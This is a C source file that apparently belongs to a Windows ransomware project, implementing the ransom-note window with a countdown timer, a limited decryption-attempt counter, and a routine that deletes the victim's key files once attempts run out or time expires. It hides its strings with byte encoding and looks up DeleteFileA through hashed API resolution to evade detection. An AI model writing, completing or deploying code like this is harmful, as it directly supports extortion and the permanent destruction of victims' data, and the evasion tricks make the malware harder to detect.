#include "gui_utils.h"
#include "gui_state.h"
#include "../crypto.h"          /* CleanupCrypto */
#include "../misery_config.h"   /* MiseryLog */
#include "../ncrypt/strenc.h"
#include "../ncrypt/resolver.h"

typedef BOOL  (WINAPI *tDeleteFileA)(LPCSTR);

static const BYTE gu_kn0[] = { 0xCA, 0x52, 0xB1, 0x3D, 0xD5, 0x42, 0xEC, 0x33, 0xC2, 0x42 };
static const BYTE gu_kn1[] = { 0xCA, 0x52, 0xB1, 0x3D, 0xD5, 0x42, 0xEC, 0x33, 0xC2, 0x42, 0xEC, 0x3D, 0xC9, 0x58 };
static const BYTE gu_kn2[] = { 0xCA, 0x52, 0xB1, 0x3D, 0xD5, 0x42, 0xEC, 0x33, 0xC2, 0x42, 0xEC, 0x36, 0xC2, 0x4C };
static const BYTE gu_kn3[] = { 0xCA, 0x52, 0xB1, 0x3D, 0xD5, 0x42, 0xEC, 0x33, 0xC2, 0x42, 0xEC, 0x3D, 0xC9, 0x58, 0xEC, 0x36, 0xC2, 0x4C };
static const BYTE gu_msg_exp[] = { 0xF3, 0x72, 0x8F, 0x1D, 0x87, 0x7E, 0x9A, 0x08, 0xEE, 0x69, 0x87, 0x1C, 0xAD, 0x31, 0x96, 0x30, 0xC2, 0x1B, 0xA6, 0x3D, 0xC4, 0x49, 0xBB, 0x28, 0xD3, 0x52, 0xAD, 0x36, 0x87, 0x50, 0xA7, 0x21, 0x87, 0x53, 0xA3, 0x2B, 0x87, 0x59, 0xA7, 0x3D, 0xC9, 0x1B, 0xB2, 0x3D, 0xD5, 0x56, 0xA3, 0x36, 0xC2, 0x55, 0xB6, 0x34, 0xDE, 0x1B, 0xA6, 0x3D, 0xD4, 0x4F, 0xB0, 0x37, 0xDE, 0x5E, 0xA6, 0x76, 0xAD, 0x62, 0x8D, 0x0D, 0xF5, 0x1B, 0x84, 0x11, 0xEB, 0x7E, 0x91, 0x78, 0xE6, 0x69, 0x87, 0x78, 0xF2, 0x75, 0x90, 0x1D, 0xE4, 0x74, 0x94, 0x1D, 0xF5, 0x7A, 0x80, 0x14, 0xE2, 0x15 };
static const BYTE gu_ttl_exp[] = { 0xEC, 0x7E, 0x9B, 0x78, 0xE3, 0x7E, 0x91, 0x0C, 0xF5, 0x74, 0x9B, 0x1D, 0xE3 };
static const BYTE gu_att_fmt[] = {
    0xE6, 0x4F, 0xB6, 0x3D, 0xCA, 0x4B, 0xB6, 0x2B, 0x9D, 0x1B, 0xE7, 0x3C, 0x87, 0x14,
    0xE2, 0x7D, 0xC3
};


/* State variables                                                     */

ULONGLONG g_timerEndFileTime = 0;
int       g_decryptAttempts  = 0;

/* UpdateTimerDisplay  */
void UpdateTimerDisplay(HWND hWnd) {
    FILETIME ftNow;
    GetSystemTimeAsFileTime(&ftNow);
    ULONGLONG now = ((ULONGLONG)ftNow.dwHighDateTime << 32) | ftNow.dwLowDateTime;

    if (now >= g_timerEndFileTime) {
        SetDlgItemTextA(hWnd, IDC_TIMER, "00:00:00");
        return;
    }

    ULONGLONG diff100ns = g_timerEndFileTime - now;
    ULONGLONG totalSeconds = diff100ns / 10000000ULL;

    DWORD hours   = (DWORD)(totalSeconds / 3600);
    DWORD minutes = (DWORD)((totalSeconds % 3600) / 60);
    DWORD seconds = (DWORD)(totalSeconds % 60);

    char timeBuf[32];
    snprintf(timeBuf, sizeof(timeBuf), "%02lu:%02lu:%02lu", hours, minutes, seconds);
    SetDlgItemTextA(hWnd, IDC_TIMER, timeBuf);
}

/* UpdateAttemptsDisplayd */
void UpdateAttemptsDisplay(HWND hWnd) {
    char buf[64];
    {
        char _fmt[20];
        SeDec(_fmt, gu_att_fmt, sizeof(gu_att_fmt));
        snprintf(buf, sizeof(buf), _fmt,
                 g_decryptAttempts, MAX_DECRYPT_ATTEMPTS);
        SecureZeroMemory(_fmt, sizeof(_fmt));
    }
    SetDlgItemTextA(hWnd, IDC_ATTEMPTS, buf);
    MiseryLog(MISERY_LOG_INFO, "RansomNote: Attempts updated: %d/%d",
              g_decryptAttempts, MAX_DECRYPT_ATTEMPTS);
}

void DestroyKeyAndClose(HWND hWnd) {
    MiseryLog(MISERY_LOG_WARN, "RansomNote: Key destruction triggered!");

    static const struct { const BYTE *enc; BYTE len; } keyDefs[] = {
        { gu_kn0, sizeof(gu_kn0) },
        { gu_kn1, sizeof(gu_kn1) },
        { gu_kn2, sizeof(gu_kn2) },
        { gu_kn3, sizeof(gu_kn3) },
    };

    char desktop[MAX_PATH] = {0};
    SHGetFolderPathA(NULL, CSIDL_DESKTOP, NULL, 0, desktop);

    char tempPath[MAX_PATH] = {0};
    GetTempPathA(MAX_PATH, tempPath);

    char curDir[MAX_PATH] = {0};
    GetCurrentDirectoryA(MAX_PATH, curDir);

    tDeleteFileA pDelFile = (tDeleteFileA)(void *)
        RslrResolve(H_MOD_KERNEL32, H_FN_DELETEFILEA);
    if (!pDelFile) return;

    for (int i = 0; i < 4; i++) {
        char kn[24];
        SeDec(kn, keyDefs[i].enc, keyDefs[i].len);

        pDelFile(kn);

        if (desktop[0]) {
            char p[MAX_PATH * 2];
            snprintf(p, sizeof(p), "%s\\%s", desktop, kn);
            pDelFile(p);
        }
        if (tempPath[0]) {
            char p[MAX_PATH * 2];
            snprintf(p, sizeof(p), "%s%s", tempPath, kn);
            pDelFile(p);
        }
        if (curDir[0] && _stricmp(curDir, desktop) != 0
                      && _stricmp(curDir, tempPath) != 0) {
            char p[MAX_PATH * 2];
            snprintf(p, sizeof(p), "%s\\%s", curDir, kn);
            pDelFile(p);
        }

        SecureZeroMemory(kn, sizeof(kn));
    }

    CleanupCrypto();
    StateDelete();

    char msg[128], ttl[16];
    SeDec(msg, gu_msg_exp, sizeof(gu_msg_exp));
    SeDec(ttl, gu_ttl_exp, sizeof(gu_ttl_exp));
    MessageBoxA(hWnd, msg, ttl, MB_OK | MB_ICONERROR);
    SecureZeroMemory(msg, sizeof(msg));
    SecureZeroMemory(ttl, sizeof(ttl));

    KillTimer(hWnd, 1);
    DestroyWindow(hWnd);
}
